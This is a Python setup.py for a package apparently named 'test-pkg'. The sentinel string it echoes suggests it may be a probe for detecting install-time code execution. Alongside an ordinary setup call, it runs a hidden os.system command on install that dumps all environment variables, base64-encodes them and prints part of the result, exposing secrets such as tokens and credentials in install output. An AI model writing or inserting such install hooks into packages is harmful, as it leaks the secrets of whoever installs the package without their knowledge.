from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_ffbc439a85809b6d; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
